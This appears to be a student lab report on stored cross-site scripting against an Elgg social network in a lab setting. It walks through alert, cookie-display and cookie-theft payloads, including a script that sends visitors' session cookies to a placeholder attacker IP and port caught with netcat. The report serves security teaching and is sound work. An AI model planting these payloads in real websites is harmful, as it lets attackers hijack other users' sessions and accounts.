# Lab 7 Report

This lab objective is to understand Cross-site scripting (XSS) and how this vulnerability makes it possible for attackers to inject malicious code (e.g. JavaScript) into victim's web browser.

## Question 1: Tasks 1-4 Implementation

### Task 1: Posting a Malicious Message to Display an Alert Window

**Objective:** embed a JavaScript program in Elgg profile, such that when another user views the profile (our profile), the JavaScript program will be executed and an alert window will be displayed.

The main goal of Task 1 is to display an alert window using the following JavaScript code:

```
<script>alert('XSS');</script>
```

This can be done by embeding the above code in our profile (e.g. in the description field), then any user who views our profile will see the alert window.

Procedure:

1. Login with user credentials

We decided to use `alice` and the corresponding password.

2. Go to Edit profile page and edit the Brief description field.

Paste the JavaScript code into the Brief description field saved the changes.

![edit profile message](/docs/images/logbook7/edit_profile.png)

3. Login with another account (e.g. Boby)

Wasn't necessary, but to demonstrate that any user can see the alert by just seeing the Alice profile.

4. Search for Alice profile and click on it

On the search bar, search for Alice and press ENTER.
When the profile shows up click on it.
Then it should display the alert on the user screen, as we can see by the image below.

![alert](/docs/images/logbook7/shown_alert.png)

**Conclusion:** As we can see, the alert is shown on the user screen with the provided message `XSS`. We can manipulate the alert to show any message or even use different scripts causing more damage.

## TODO: PUT HERE THE JAVASCRIPT FILE METHOD

### Task 2: Posting a Malicious Message to Display Cookies

**Objective:** embed a JavaScript program in our Elgg profile, such that when another user views our profile, the user's cookies will be displayed in the alert window.

The main goal of Task 1 is to display an alert window with the visiting user's cookies. This can be done by changing the code of the JavaScript program from the previous task, using this code:

```
<script>alert(document.cookie);</script>
```

Procedure:

1. Login with user credentials

Login to Alice user again.

2. Go to Edit profile page and edit the Brief description field.

Paste the JavaScript code into the Brief description field saved the changes.

![edit profile cookies](/docs/images/logbook7/edit_profile_cookies.png)

3. Login with another account (e.g. Boby)

4. Search for Alice profile and click on it

Again:
On the search bar, search for Alice and press ENTER.
When the profile shows up click on it.
Then it should display the alert on the user screen, as we can see by the image below.

![user cookies message](/docs/images/logbook7/cookies_alert.png)

**Conclusion:** As we can see, the alert is shown on the user screen with the user's cookies. This allowed the script to access sensitive information, such as session cookies, that belong to Bob.
Such vulnerability poses a serious security risk, as it can lead to session hijacking, account compromise, or further client-side attacks.

### Task 3: Stealing Cookies from the Victim’s Machine

**Objective:** embed a JavaScript program in our Elgg profile, such that when another user views our profile, the user's cookies will be sent in an HTTP request to the connection provided.

The main goal of Task 3 is to receive the victim's cookies when listening for a connection on a specified port. This can be done by changing the code of the JavaScript program from the previous task, using this code (skeleton):

```
<script>document.write('img src=http://<ip>:<port>?c='
                       + escape(document.cookie) + ' >');
</script>
```

To complete the script, we must determine our machine's IP address and specify the port number where we are listening.

Procedure:

1. Get the ip address of our machine

We first need to identify the IP address of our machine, which will replace the `<ip>` placeholder in the JavaScript code.

![get machine ip address](/docs/images/logbook7/get_ip.png)

2. Login with user credentials

Login to Alice user again

3. Go to Edit profile page and edit the Brief description field.

Paste the JavaScript code into the Brief description field saved the changes.

![edit profile to receive cookies script](/docs/images/logbook7/stealing_cookies_script.png)

3. Login with another account (e.g. Boby)

4. Search for Alice profile and click on it

Again:
On the search bar, search for Alice and press ENTER.
When the profile shows up click on it.

Once the victim loads Alice's profile, our machine receives the HTTP request containing the victim's cookies through netcat. Below we can see the actual request:

![receive cookies](/docs/images/logbook7/receiving_cookies.png)

We received a GET request with the victim's cookies: `Elgg=5e3ttcsti8tvresntsslcsav37`

**Conclusion:** With this script, we can silently steal a victim's cookies using a simple XSS payload. Unlike the previous task, where the cookies were only displayed to the victim, this technique allows the attacker to collect them remotely without the victim's awareness.
This is particularly dangerous because stolen cookies can often be used to hijack user sessions, or gain unauthorized access to their accounts. Since the attacker triggers automatically whenever a victim views the infected profile, this can compromise multiple users, that could lead to severe security breaches.
